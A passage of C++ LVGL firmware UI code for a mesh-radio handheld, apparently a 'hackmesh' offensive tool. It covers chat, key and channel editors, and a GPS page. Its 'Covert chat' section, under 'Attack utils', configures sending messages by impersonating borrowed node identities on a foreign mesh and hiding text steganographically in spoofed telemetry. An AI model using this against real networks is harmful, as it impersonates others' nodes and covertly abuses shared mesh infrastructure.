    if (!g_chans.channels_count) o = "LongFast (default)";
    lv_dropdown_set_options(ddIdChan, o.c_str()); }  // defaults to the first stored channel
  fullWidth(ddIdChan);
  focusable(ddIdChan);
  addBtn(page, LV_SYMBOL_UPLOAD " Send NodeInfo", idNodeInfoCb);
  addBack(page, meshBackCb);
  lv_group_focus_obj(taIdLong);
}

// ---- Chat (as our identity, on a channel, any portnum) ----------------------
// Send/receive normal text-protocol messages as OUR node. The portnum is
// configurable (default 1 = TEXT_MESSAGE_APP). Incoming messages on the tuned
// channel appear in the log below (rebuilt on change in screenService).
static void postChat(const hackmesh_Chat &ch) { postCmd(CMD_CHAT, hackmesh_Chat_fields, ch); }
// Chat session config held in statics so it survives page navigation - the
// conversation screen and its Options screen are separate pages.
static uint8_t s_chatChan = 0x08;
static char s_chatKeyB64[48] = "AQ==";
static uint32_t s_chatPort = 1;
static bool s_chatInited = false;  // seed the session from the first stored channel once

// Seed the chat session (channel hash + key) from the FIRST stored channel, so
// device-initiated sends — the BINGO NodeInfo beacon and chat — default to the
// user's ACTUAL primary channel from power-on. The raw 0x08 fallback is LongFast's
// hash and is wrong on any other preset (e.g. MediumFast = 0x1f), so on-air nobody
// could decode the beacon until the chat page was opened (which used to be the only
// place this ran). Idempotent; safe to call at boot and on chat-page open.
static void chatSeedFromPrimary() {
  if (s_chatInited) return;
  s_chatInited = true;
  channelsGet(&g_chans);  // pull the stored channels/keys into the shared snapshots
  keysGet(&g_keys);
  if (g_chans.channels_count == 0) return;  // no stored channels: keep the 0x08/AQ== default
  const hackmesh_Channel &c = g_chans.channels[0];
  if (c.hash) s_chatChan = c.hash;
  s_chatKeyB64[0] = 0;
  for (int i = 0; i < (int)g_keys.keys_count; i++)
    if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, s_chatKeyB64, sizeof(s_chatKeyB64)); break; }
  if (!s_chatKeyB64[0]) strlcpy(s_chatKeyB64, "AQ==", sizeof(s_chatKeyB64));
}

static void postChatAction(uint32_t action, const char *text) {
  hackmesh_Chat ch = hackmesh_Chat_init_zero;
  ch.action = action;
  ch.channel = s_chatChan;
  ch.key.size = b64decode(s_chatKeyB64, ch.key.bytes, sizeof(ch.key.bytes));
  ch.portnum = s_chatPort;
  if (text) strlcpy(ch.text, text, sizeof(ch.text));
  postChat(ch);
}
static void openChat(lv_event_t *);
// Pull the Options-screen fields into the session statics.
static void chatReadFields() {
  s_chatChan = (uint8_t)strtoul(lv_textarea_get_text(taChatChan), nullptr, 16);
  strlcpy(s_chatKeyB64, lv_textarea_get_text(taChatKey), sizeof(s_chatKeyB64));
  s_chatPort = (uint32_t)strtoul(lv_textarea_get_text(taChatPort), nullptr, 10);
}
static void chatApplyCb(lv_event_t *) {  // Options: commit + listen + back to chat
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taChatChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taChatKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  chatReadFields();
  postChatAction(0, nullptr);  // LISTEN on the chosen channel
  openChat(nullptr);
}
static void chatAnnounceCb(lv_event_t *) {  // Options: announce our NodeInfo here
  chatReadFields();
  postChatAction(2, nullptr);
}
static void chatSendCb(lv_event_t *) {  // conversation: send the typed message
  const char *t = lv_textarea_get_text(taChatText);
  if (!t[0]) return;
  postChatAction(1, t);
  lv_textarea_set_text(taChatText, "");
}
static void chatChanPickCb(lv_event_t *) {  // Options: prefill hash + key from a stored channel
  int sel = lv_dropdown_get_selected(ddChatChan);  // 0 = (custom)
  if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
  const hackmesh_Channel &c = g_chans.channels[sel - 1];
  char h[8];
  snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
  lv_textarea_set_text(taChatChan, h);
  char b64[48] = "";
  for (int i = 0; i < (int)g_keys.keys_count; i++)
    if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
  lv_textarea_set_text(taChatKey, b64);
}
// One chat bubble: a full-width row that aligns a rounded, colored bubble to the
// right (me, green) or left (them, gray, with a purple sender name). The whole
// row is a focus stop so the wheel/trackball scrolls through history.
static void addChatBubble(lv_obj_t *parent, uint32_t from, bool mine, const char *text) {
  lv_obj_t *row = lv_obj_create(parent);
  lv_obj_remove_style_all(row);
  lv_obj_set_width(row, lv_pct(100));
  lv_obj_set_height(row, LV_SIZE_CONTENT);
  lv_obj_set_flex_flow(row, LV_FLEX_FLOW_ROW);
  lv_obj_set_flex_align(row, mine ? LV_FLEX_ALIGN_END : LV_FLEX_ALIGN_START,
                        LV_FLEX_ALIGN_START, LV_FLEX_ALIGN_START);
  lv_obj_set_style_pad_ver(row, 2, 0);
  lv_obj_clear_flag(row, LV_OBJ_FLAG_SCROLLABLE);

  lv_obj_t *bub = lv_obj_create(row);
  lv_obj_remove_style_all(bub);
  lv_obj_set_width(bub, LV_SIZE_CONTENT);
  lv_obj_set_style_max_width(bub, 200, 0);  // wrap long lines (bench-tune per panel)
  lv_obj_set_height(bub, LV_SIZE_CONTENT);
  lv_obj_set_style_radius(bub, 10, 0);
  lv_obj_set_style_pad_all(bub, 6, 0);
  lv_obj_set_style_bg_opa(bub, LV_OPA_COVER, 0);
  lv_obj_set_style_bg_color(bub, thm(mine ? C_ACCENT : C_LINE), 0);
  lv_obj_set_flex_flow(bub, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_pad_row(bub, 1, 0);
  lv_obj_clear_flag(bub, LV_OBJ_FLAG_SCROLLABLE);

  if (!mine) {  // sender header (them only)
    char who[48];
    if (!nodeDbName(from, who, sizeof(who))) snprintf(who, sizeof(who), "!%08x", (unsigned)from);
    lv_obj_t *nm = lv_label_create(bub);
    lv_label_set_text(nm, who);
    lv_obj_set_style_text_color(nm, thm(C_ACCENT2), 0);
  }
  lv_obj_t *msg = lv_label_create(bub);
  lv_label_set_long_mode(msg, LV_LABEL_LONG_WRAP);
  lv_obj_set_width(msg, LV_SIZE_CONTENT);
  lv_obj_set_style_max_width(msg, 188, 0);  // <= bubble max minus padding
  lv_label_set_text(msg, text);
  lv_obj_set_style_text_color(msg, thm(mine ? C_ON_ACCENT : C_FG), 0);
  // Bubbles are PURELY visual: never focusable/clickable, so an accidental press
  // can't land on one and enter LVGL edit-mode (which would trap the encoder and
  // stop scrolling). History scrolls via the chatLog container itself.
}
// Chat Options - the setup that used to crowd the chat page: channel picker,
// hash/key, portnum, and announce-NodeInfo. Reached from the chat's gear button;
// Back returns to the conversation.
static void openChatOptions(lv_event_t *) {
  page = newPage("Chat options");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  fieldLabel(page, "channel (prefills hash + key)");
  ddChatChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddChatChan, o.c_str()); }
  fullWidth(ddChatChan);
  // Preselect the channel matching the current session hash (so it shows the
  // active channel, not "(custom)"). Set BEFORE wiring the callback so it
  // doesn't fire and clobber the fields.
  for (int i = 0; i < (int)g_chans.channels_count; i++)
    if (g_chans.channels[i].hash == s_chatChan) { lv_dropdown_set_selected(ddChatChan, i + 1); break; }
  lv_obj_add_event_cb(ddChatChan, chatChanPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddChatChan);
  char h[8], pn[8];
  snprintf(h, sizeof(h), "0x%02X", (unsigned)s_chatChan);
  snprintf(pn, sizeof(pn), "%u", (unsigned)s_chatPort);
  taChatChan = txtFieldAdv(page, "channel hash (hex)", h);
  taChatKey = txtFieldAdv(page, "key base64 (AQ==)", s_chatKeyB64);
  taChatPort = numField(page, "portnum (1 = text)", pn);
  addBtn(page, LV_SYMBOL_OK " Apply & Listen", chatApplyCb);
  addBtn(page, LV_SYMBOL_UPLOAD " Announce NodeInfo", chatAnnounceCb);
  addBack(page, openChat);  // Back = return to the conversation
  lv_group_focus_obj(ddChatChan);
}
// Chat - full-screen conversation (the home of the chat app). The bubble log
// fills most of the screen; a message box + Send sit at the bottom; a gear
// button opens Options (channel/portnum/announce). Back leaves the chat app.
// A transparent, non-scrollable horizontal strip that packs its children on one
// row (used for the chat's top + bottom bars so controls sit side by side).
static lv_obj_t *hBar(lv_obj_t *parent) {
  lv_obj_t *b = lv_obj_create(parent);
  lv_obj_remove_style_all(b);
  lv_obj_set_width(b, lv_pct(100));
  lv_obj_set_height(b, LV_SIZE_CONTENT);
  lv_obj_set_flex_flow(b, LV_FLEX_FLOW_ROW);
  lv_obj_set_flex_align(b, LV_FLEX_ALIGN_START, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);
  lv_obj_set_style_pad_column(b, 4, 0);
  lv_obj_clear_flag(b, LV_OBJ_FLAG_SCROLLABLE);
  return b;
}
// The current chat channel's display name: the stored channel whose hash AND key
// match the session, else "custom" (a hand-entered hash/key isn't a saved channel).
static const char *chatChannelName() {
  for (int i = 0; i < (int)g_chans.channels_count; i++) {
    if (g_chans.channels[i].hash != s_chatChan) continue;
    char b64[48] = "";
    for (int k = 0; k < (int)g_keys.keys_count; k++)
      if (g_keys.keys[k].id == g_chans.channels[i].key_id) {
        b64encode(g_keys.keys[k].psk.bytes, g_keys.keys[k].psk.size, b64, sizeof(b64));
        break;
      }
    if (!strcmp(b64, s_chatKeyB64))
      return g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)";
  }
  return "custom";
}
static void openChat(lv_event_t *) {
  s_utilsFocus = 3;  // "Chat" in Utils
  page = newPage("Chat");
  lv_obj_set_style_pad_all(page, 4, 0);  // trim the wide default page margin...
  lv_obj_set_style_pad_row(page, 3, 0);  // ...and tighten the gap between bars/log
  channelsGet(&g_chans);  // fresh, for the default-seed + the channel-name label
  keysGet(&g_keys);

  chatSeedFromPrimary();  // default chat/beacon to the first stored channel (once)

  // Top bar: gear (Options) + Back, side by side.
  lv_obj_t *top = hBar(page);
  lv_obj_t *opt = addBtn(top, LV_SYMBOL_SETTINGS, openChatOptions);
  lv_obj_set_width(opt, LV_SIZE_CONTENT);
  lv_obj_t *bk = addBtn(top, LV_SYMBOL_LEFT " Back", utilsBackCb);
  lv_obj_set_width(bk, LV_SIZE_CONTENT);
  s_backCb = utilsBackCb;  // physical Backspace mirrors the Back button
  // Channel name next to Back (or "custom" for a hand-entered hash/key).
  lv_obj_t *chl = lv_label_create(top);
  char cn[28];
  snprintf(cn, sizeof(cn), "# %s", chatChannelName());
  lv_label_set_text(chl, cn);
  lv_obj_set_flex_grow(chl, 1);
  lv_obj_set_style_text_color(chl, thm(C_CYAN), 0);
  lv_obj_set_style_text_align(chl, LV_TEXT_ALIGN_RIGHT, 0);

  // Conversation: fills all the leftover height between the two bars and is the
  // single scroll target (focus it, press to scroll with the wheel; swipe on the
  // T-Deck touch). Bubbles themselves are inert so a stray press can't trap focus.
  chatLog = lv_obj_create(page);
  lv_obj_set_width(chatLog, lv_pct(100));
  lv_obj_set_flex_grow(chatLog, 1);
  lv_obj_set_flex_flow(chatLog, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_bg_opa(chatLog, LV_OPA_TRANSP, 0);
  lv_obj_set_style_border_width(chatLog, 0, 0);
  lv_obj_set_style_pad_all(chatLog, 2, 0);
  lv_obj_set_scroll_dir(chatLog, LV_DIR_VER);  // vertical only
  focusable(chatLog);  // encoder can select + scroll the log (edit-mode); touch swipes
  if (!chatCount()) {  // fresh conversation: a placeholder instead of a blank void
    lv_obj_t *ph = lv_label_create(chatLog);  // inert; the first bubble rebuild removes it
    char pt[64];
    snprintf(pt, sizeof(pt), "no messages yet - listening on %s", chatChannelName());
    lv_label_set_text(ph, pt);
    lv_obj_set_style_text_color(ph, thm(C_MUTED), 0);
  }

  // Bottom bar: message box + Send. Use DETERMINISTIC widths (not flex-grow): a
  // grow'd textarea next to a content-sized button was eating the row and
  // starving Send's hit-rect, so a touch tap on Send never landed.
  lv_obj_t *bottom = hBar(page);
  taChatText = lv_textarea_create(bottom);
  lv_textarea_set_one_line(taChatText, true);
  lv_textarea_set_placeholder_text(taChatText, "message (long-press to exit edit)");
  lv_obj_set_width(taChatText, lv_pct(72));
  focusable(taChatText);
  lv_obj_t *send = addBtn(bottom, "Send", chatSendCb);
  lv_obj_set_width(send, lv_pct(24));

  s_chatSeqSeen = 0;             // force a fresh render of history on entry
  s_chatSeqToasted = chatSeq();  // on-page messages render as bubbles, not toasts
  postChatAction(0, nullptr);    // (re)start listening on the session channel
  lv_group_focus_obj(taChatText);
}
// ---- Covert chat — talk OVER a foreign mesh via borrowed identities --------
// (tools/covert, docs/impersonate.md "covert channel"). Options picks the two
// borrowed nodes (X = we send as, Y = "recipient" the mesh floods to) and the
// A-B shared key; the page itself is the same conversation shape as Chat.
static uint32_t s_covX = 0, s_covY = 0;  // borrowed identities
static char s_covKeyB64[48] = "";
static bool s_covStego = false;          // false = PKI-DM shape; true = stego telemetry
static char s_covChan[8] = "0x08";       // stego mode: mesh channel hash
static uint32_t s_covSeqSeen = 0;
static lv_obj_t *taCovKey = nullptr, *taCovText = nullptr;
static lv_obj_t *ddCovMethod = nullptr, *taCovChan = nullptr;

static void postCovertAction(uint32_t action, const char *text) {
  hackmesh_Covert cv = hackmesh_Covert_init_zero;
  cv.action = action;
  cv.from = s_covX;
  cv.to = s_covY;
  cv.key.size = b64decode(s_covKeyB64, cv.key.bytes, sizeof(cv.key.bytes));
  cv.mode = s_covStego ? 1 : 0;
  cv.channel = (uint8_t)strtoul(s_covChan, nullptr, 16);
  if (text) strlcpy(cv.text, text, sizeof(cv.text));
  postCmd(CMD_COVERT, hackmesh_Covert_fields, cv);
}
static void openCovert(lv_event_t *);
static void openCovertOptions(lv_event_t *);
static void covertApplyCb(lv_event_t *) {
  s_covStego = lv_dropdown_get_selected(ddCovMethod) == 1;
  strlcpy(s_covKeyB64, lv_textarea_get_text(taCovKey), sizeof(s_covKeyB64));
  // s_covX / s_covY are kept in sync by the node typeahead(s) on this page.
  if (s_covStego) {
    if (!s_covKeyB64[0]) { screenNotify("need the mesh channel PSK", true); return; }
    uint32_t h;
    if (!parseNum(lv_textarea_get_text(taCovChan), 16, &h) || h > 0xFF) {
      screenNotify("bad channel hash (hex, e.g. 0x08)", true);
      return;
    }
    strlcpy(s_covChan, lv_textarea_get_text(taCovChan), sizeof(s_covChan));
    postCovertAction(0, nullptr);  // stego needs only the mesh channel key (s_covX = 0 -> random)
    openCovert(nullptr);
    return;
  }
  if (!s_covX || !s_covY || s_covX == s_covY) {  // need a real pair
    screenNotify("need two different borrowed nodes", true);
    return;
  }
  if (!s_covKeyB64[0]) { screenNotify("need the shared key", true); return; }
  postCovertAction(0, nullptr);  // LISTEN
  openCovert(nullptr);
}
static void covMethodPickCb(lv_event_t *e) {
  s_covStego = lv_dropdown_get_selected(lv_event_get_target(e)) == 1;
  openCovertOptions(nullptr);  // rebuild: each method shows only its own fields
}
static void openCovertOptions(lv_event_t *) {
  page = newPage("Covert options");
  fieldLabel(page, "method");
  ddCovMethod = lv_dropdown_create(page);
  lv_dropdown_set_options(ddCovMethod,
      "Covert DM - borrowed pair (no mesh key)\n"
      "Stego telemetry - broadcast (mesh key)");
  lv_dropdown_set_selected(ddCovMethod, s_covStego ? 1 : 0);
  lv_obj_add_event_cb(ddCovMethod, covMethodPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddCovMethod);
  focusable(ddCovMethod);
  if (!s_covStego) {
    fieldLabel(page, "DMs ride channel 0 between two nodes the mesh KNOWS -");
    fieldLabel(page, "relays flood them unread; the real endpoints drop them");
    fieldLabel(page, "as key-mismatch noise. No mesh key needed.");
    nodeTypeahead(page, "send as (borrowed node, known to their mesh)", &s_covX, nullptr);
    nodeTypeahead(page, "to (borrowed node they flood DMs to)", &s_covY, nullptr);
    taCovKey = txtField(page, "shared key base64 (yours, NOT the mesh PSK)", s_covKeyB64);
    taCovChan = nullptr;
  } else {
    fieldLabel(page, "text hides in an unknown protobuf field of normal-looking");
    fieldLabel(page, "telemetry: every decoder skips it silently, every relay");
    fieldLabel(page, "floods it. Steganographic, not encrypted - needs the key.");
    taCovChan = txtField(page, "channel hash (hex, 0x08 = LongFast)", s_covChan);
    nodeTypeahead(page, "send as (borrowed sender; blank = random each msg)", &s_covX, "(random sender)");
    taCovKey = txtField(page, "mesh channel PSK base64", s_covKeyB64);
  }
  addBtn(page, LV_SYMBOL_OK " Apply & Listen", covertApplyCb);
  addBack(page, openCovert);
  lv_group_focus_obj(ddCovMethod);
}
static void covertSendCb(lv_event_t *) {
  const char *t = lv_textarea_get_text(taCovText);
  if (!t[0]) return;
  // Unconfigured (DM: no borrowed pair; stego: no key) sends would go out as
  // !00000000 / unkeyed garbage - point at the setup instead.
  if (s_covStego ? !s_covKeyB64[0] : (!s_covX || !s_covY)) {
    screenNotify("set up identities + key first (gear)", true);
    return;
  }
  postCovertAction(1, t);
  lv_textarea_set_text(taCovText, "");
}
static void openCovert(lv_event_t *) {
  s_attackFocus = 6;  // "Covert" in Attack utils
  page = newPage("Covert");
  lv_obj_set_style_pad_all(page, 4, 0);
  lv_obj_set_style_pad_row(page, 3, 0);

  lv_obj_t *top = hBar(page);
  lv_obj_t *opt = addBtn(top, LV_SYMBOL_SETTINGS, openCovertOptions);
  lv_obj_set_width(opt, LV_SIZE_CONTENT);
  lv_obj_t *bk = addBtn(top, LV_SYMBOL_LEFT " Back", attackBackCb);
  lv_obj_set_width(bk, LV_SIZE_CONTENT);
  s_backCb = attackBackCb;
  lv_obj_t *chl = lv_label_create(top);
  char cn[40];
  if (s_covStego) snprintf(cn, sizeof(cn), "stego ch=0x%02x", (unsigned)strtoul(s_covChan, nullptr, 16));
  else snprintf(cn, sizeof(cn), "!%08x>!%08x", (unsigned)s_covX, (unsigned)s_covY);
  lv_label_set_text(chl, (s_covStego || (s_covX && s_covY)) ? cn : "(set up in the gear page)");
  lv_obj_set_flex_grow(chl, 1);
  lv_obj_set_style_text_color(chl, thm(C_ACCENT2), 0);
  lv_obj_set_style_text_align(chl, LV_TEXT_ALIGN_RIGHT, 0);

  covertLog = lv_obj_create(page);
  lv_obj_set_width(covertLog, lv_pct(100));
  lv_obj_set_flex_grow(covertLog, 1);
  lv_obj_set_flex_flow(covertLog, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_bg_opa(covertLog, LV_OPA_TRANSP, 0);
  lv_obj_set_style_border_width(covertLog, 0, 0);
  lv_obj_set_style_pad_all(covertLog, 2, 0);
  lv_obj_set_scroll_dir(covertLog, LV_DIR_VER);
  focusable(covertLog);
  if (!covertCount()) {  // fresh conversation: a placeholder instead of a blank void
    lv_obj_t *ph = lv_label_create(covertLog);  // inert; the first bubble rebuild removes it
    lv_label_set_text(ph, "no messages yet - set up + listen in the gear page");
    lv_obj_set_style_text_color(ph, thm(C_MUTED), 0);
  }

  lv_obj_t *bottom = hBar(page);
  taCovText = lv_textarea_create(bottom);
  lv_textarea_set_one_line(taCovText, true);
  lv_textarea_set_placeholder_text(taCovText, "message (long-press to exit edit)");
  lv_obj_set_width(taCovText, lv_pct(72));
  focusable(taCovText);
  lv_obj_t *send = addBtn(bottom, "Send", covertSendCb);
  lv_obj_set_width(send, lv_pct(24));

  s_covSeqSeen = 0;  // fresh render on entry
  lv_group_focus_obj(taCovText);
}
// ---- Keys editor (named PSKs; decryption tries every key) -------------------
static void keySaveCb(lv_event_t *) {
  if (!validKeyB64(lv_textarea_get_text(taKeyPsk))) {
    screenNotify("bad PSK (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  int idx = g_editIdx;
  if (idx < 0) {
    if (g_keys.keys_count >= 16) { screenNotify("key store full (16)", true); return; }
    idx = g_keys.keys_count++;
    g_keys.keys[idx] = hackmesh_Key_init_zero;
    uint32_t mx = 0;
    for (int i = 0; i < (int)g_keys.keys_count; i++)
      if (g_keys.keys[i].id > mx) mx = g_keys.keys[i].id;
    g_keys.keys[idx].id = mx + 1;  // fresh id (channels reference keys by id)
  }
  strlcpy(g_keys.keys[idx].name, lv_textarea_get_text(taKeyName), sizeof(g_keys.keys[idx].name));
  g_keys.keys[idx].psk.size = b64decode(lv_textarea_get_text(taKeyPsk),
                                        g_keys.keys[idx].psk.bytes, sizeof(g_keys.keys[idx].psk.bytes));
  postCmdBig(CMD_SET_KEYS, hackmesh_Keys_fields, g_keys);
  s_keysJustSaved = true;
  openKeys(nullptr);
}
static void keyDeleteConfirmed(lv_event_t *) {  // runs after the confirm modal closes
  int idx = g_editIdx;
  if (idx >= 0 && idx < (int)g_keys.keys_count) {
    for (int i = idx; i + 1 < (int)g_keys.keys_count; i++) g_keys.keys[i] = g_keys.keys[i + 1];
    g_keys.keys_count--;
    postCmdBig(CMD_SET_KEYS, hackmesh_Keys_fields, g_keys);
    s_keysJustSaved = true;
  }
  openKeys(nullptr);
}
static void keyDeleteCb(lv_event_t *) {
  int idx = g_editIdx;
  if (idx < 0 || idx >= (int)g_keys.keys_count) return;
  channelsGet(&g_chans);  // count the channels that reference this key
  int refs = 0;
  for (int i = 0; i < (int)g_chans.channels_count; i++)
    if (g_chans.channels[i].key_id == g_keys.keys[idx].id) refs++;
  char m[96];
  if (refs) snprintf(m, sizeof(m), "Delete this key?\n%d channel(s) reference it.", refs);
  else strlcpy(m, "Delete this key?", sizeof(m));
  confirmModal(m, keyDeleteConfirmed);
}
static void keysBackCb(lv_event_t *) { openKeys(nullptr); }
static void editKey(int idx) {
  g_editIdx = idx;
  page = newPage("Edit key");
  char b64[48] = "";
  if (idx >= 0) b64encode(g_keys.keys[idx].psk.bytes, g_keys.keys[idx].psk.size, b64, sizeof(b64));
  taKeyName = txtField(page, "key name", idx >= 0 ? g_keys.keys[idx].name : "");
  taKeyPsk = txtField(page, "PSK base64 (AQ==)", b64);
  addBtn(page, LV_SYMBOL_SAVE " Save", keySaveCb);
  if (idx >= 0) addBtn(page, LV_SYMBOL_TRASH " Delete", keyDeleteCb);
  addBack(page, keysBackCb);
  lv_group_focus_obj(taKeyName);
}
static void keyRowCb(lv_event_t *e) {
  editKey((int)(intptr_t)lv_obj_get_user_data(lv_event_get_current_target(e)));
}
static void addKeyCb(lv_event_t *) { editKey(-1); }
static void openKeys(lv_event_t *) {
  s_meshFocus = 2;
  if (!s_keysJustSaved) keysGet(&g_keys);  // local edit already holds the truth
  s_keysJustSaved = false;
  page = newPage("Keys");
  for (int i = 0; i < (int)g_keys.keys_count; i++) {
    lv_obj_t *b = addBtn(page, g_keys.keys[i].name[0] ? g_keys.keys[i].name : "(unnamed)", keyRowCb);
    lv_obj_set_user_data(b, (void *)(intptr_t)i);
  }
  addBtn(page, LV_SYMBOL_PLUS " Add key", addKeyCb);
  addBack(page, meshBackCb);
}

// ---- Channels editor (name + header hash + a key reference) ------------------
static void chSaveCb(lv_event_t *) {
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taChHash), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  int idx = g_editIdx;
  if (idx < 0) {
    if (g_chans.channels_count >= 16) { screenNotify("channel store full (16)", true); return; }
    idx = g_chans.channels_count++;
    g_chans.channels[idx] = hackmesh_Channel_init_zero;
  }
  strlcpy(g_chans.channels[idx].name, lv_textarea_get_text(taChName), sizeof(g_chans.channels[idx].name));
  g_chans.channels[idx].hash = (uint8_t)strtoul(lv_textarea_get_text(taChHash), nullptr, 16);
  int sel = lv_dropdown_get_selected(ddChKey);  // 0 = (none), else key index+1
  g_chans.channels[idx].key_id =
      (sel > 0 && sel - 1 < (int)g_keys.keys_count) ? g_keys.keys[sel - 1].id : 0;
  postCmdBig(CMD_SET_CHANNELS, hackmesh_Channels_fields, g_chans);
  s_chansJustSaved = true;
  openChannels(nullptr);
}
static void chDeleteConfirmed(lv_event_t *) {  // runs after the confirm modal closes
  int idx = g_editIdx;
  if (idx >= 0 && idx < (int)g_chans.channels_count) {
    for (int i = idx; i + 1 < (int)g_chans.channels_count; i++) g_chans.channels[i] = g_chans.channels[i + 1];
    g_chans.channels_count--;
    postCmdBig(CMD_SET_CHANNELS, hackmesh_Channels_fields, g_chans);
    s_chansJustSaved = true;
  }
  openChannels(nullptr);
}
static void chDeleteCb(lv_event_t *) {
  confirmModal("Delete this channel?", chDeleteConfirmed);
}
static void chBackCb(lv_event_t *) { openChannels(nullptr); }
// Compute the header hash from the current name + selected key (XOR name ^ XOR
// expanded PSK) - same as the web ⚙, so a channel built on-device gets the
// correct hash instead of a hand-typed guess.
static void chComputeCb(lv_event_t *) {
  int sel = lv_dropdown_get_selected(ddChKey);  // 0 = (none) -> unencrypted
  const uint8_t *psk = nullptr;
  size_t plen = 0;
  if (sel > 0 && sel - 1 < (int)g_keys.keys_count) {
    psk = g_keys.keys[sel - 1].psk.bytes;
    plen = g_keys.keys[sel - 1].psk.size;
  }
  uint8_t hh = meshChannelHash(lv_textarea_get_text(taChName), psk, plen);
  char b[8];
  snprintf(b, sizeof(b), "0x%02X", hh);
  lv_textarea_set_text(taChHash, b);
}
static void editChannel(int idx) {
  g_editIdx = idx;
  keysGet(&g_keys);  // populate the key dropdown from the current key store
  page = newPage("Edit channel");
  taChName = txtField(page, "channel name", idx >= 0 ? g_chans.channels[idx].name : "");
  char h[8] = "0x00";
  if (idx >= 0) snprintf(h, sizeof(h), "0x%02X", (unsigned)g_chans.channels[idx].hash);
  taChHash = txtField(page, "channel hash (hex)", h);
  fieldLabel(page, "key");
  ddChKey = lv_dropdown_create(page);
  { String o = "(none)";
    for (int i = 0; i < (int)g_keys.keys_count; i++) { o += "\n"; o += g_keys.keys[i].name[0] ? g_keys.keys[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddChKey, o.c_str()); }
  uint32_t kid = idx >= 0 ? g_chans.channels[idx].key_id : 0;
  int selSel = 0;
  for (int i = 0; i < (int)g_keys.keys_count; i++) if (g_keys.keys[i].id == kid) { selSel = i + 1; break; }
  lv_dropdown_set_selected(ddChKey, selSel);
  fullWidth(ddChKey);
  focusable(ddChKey);
  addBtn(page, LV_SYMBOL_SETTINGS " Compute hash", chComputeCb);
  addBtn(page, LV_SYMBOL_SAVE " Save", chSaveCb);
  if (idx >= 0) addBtn(page, LV_SYMBOL_TRASH " Delete", chDeleteCb);
  addBack(page, chBackCb);
  lv_group_focus_obj(taChName);
}
static void chRowCb(lv_event_t *e) {
  editChannel((int)(intptr_t)lv_obj_get_user_data(lv_event_get_current_target(e)));
}
static void addChCb(lv_event_t *) { editChannel(-1); }
static void openChannels(lv_event_t *) {
  s_meshFocus = 1;
  if (!s_chansJustSaved) channelsGet(&g_chans);  // local edit already holds the truth
  s_chansJustSaved = false;
  page = newPage("Channels");
  for (int i = 0; i < (int)g_chans.channels_count; i++) {
    lv_obj_t *b = addBtn(page, g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)", chRowCb);
    lv_obj_set_user_data(b, (void *)(intptr_t)i);
  }
  addBtn(page, LV_SYMBOL_PLUS " Add channel", addChCb);
  addBack(page, meshBackCb);
}

static void openTime(lv_event_t *);
static void gpsToggleCb(lv_event_t *e) {
  bool on = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
  gpsSetEnabled(on);  // software gate (stops parsing + geotag), persisted
#if defined(BOARD_HAS_GPS_GATE)
  powerGpsEnable(on);  // gated boards (T-Pager): also cut/restore the rail (UI task -> I2C safe)
#endif
  openTime(nullptr);  // rebuild so the link/status rows reflect the change
}
static void fmtLocalTime(char *out, size_t cap) {
  time_t local = time(nullptr) + powerTzMin() * 60;  // device clock is UTC
  struct tm t;
  gmtime_r(&local, &t);
  strftime(out, cap, "%Y-%m-%d %H:%M:%S", &t);
}
// The live rows of the GPS/Time table - shared by openTime and the 1 s poll in
// screenService. Fixed row order (0 link, 1 GPS, 2 position) so the poll can
// rewrite cells in place; the RTC row (3) is static, written only at open.
static void timeRows(lv_obj_t *t) {
  char l[64];
  GpsFix fx = gpsFix();
  // Link liveness - proves we're actually talking to the module (vs powered but
  // silent = dead/miswired), independent of whether it has a fix yet.
  uint32_t rx = gpsLastRxMs();
  uint32_t age = rx ? (millis() - rx) : 0;
  const char *link = !gpsEnabled() ? "off"
                     : rx == 0            ? "NO DATA (silent)"
                     : age < 3000         ? "LIVE (NMEA streaming)"
                                          : "stale (no recent data)";
  kvRow(t, 0, "link", link);
  snprintf(l, sizeof(l), "%s   sats %u", fx.valid ? "fix" : "no fix", (unsigned)fx.sats);
  kvRow(t, 1, "GPS", l);
  if (fx.valid) snprintf(l, sizeof(l), "%.5f, %.5f", fx.lat, fx.lon);
  else strlcpy(l, "-", sizeof(l));
  kvRow(t, 2, "position", l);
}
static void openTime(lv_event_t *) {
  s_setFocus = 3;  // "GPS & Time" in the Settings menu
  page = newPage("GPS / Time");
  char l[64];
  fieldLabel(page, "local time");
  fmtLocalTime(l, sizeof(l));
  timeLbl = infoRow(page, l);  // ticked live in screenService()
  s_timeTbl = kvTable(page);
  timeRows(s_timeTbl);  // rows 0-2 ticked live in screenService()
  snprintf(l, sizeof(l), "%s   TZ %+d min", powerRtcPresent() ? "ok" : "absent", (int)powerTzMin());
  kvRow(s_timeTbl, 3, "RTC", l);
  // GPS on/off — shown on every board. Gated boards (T-Pager) cut the rail;
  // rail-shared boards (T-Deck) stop parsing + geotagging in software.
  switchRow(page, "GPS", gpsEnabled(), gpsToggleCb);
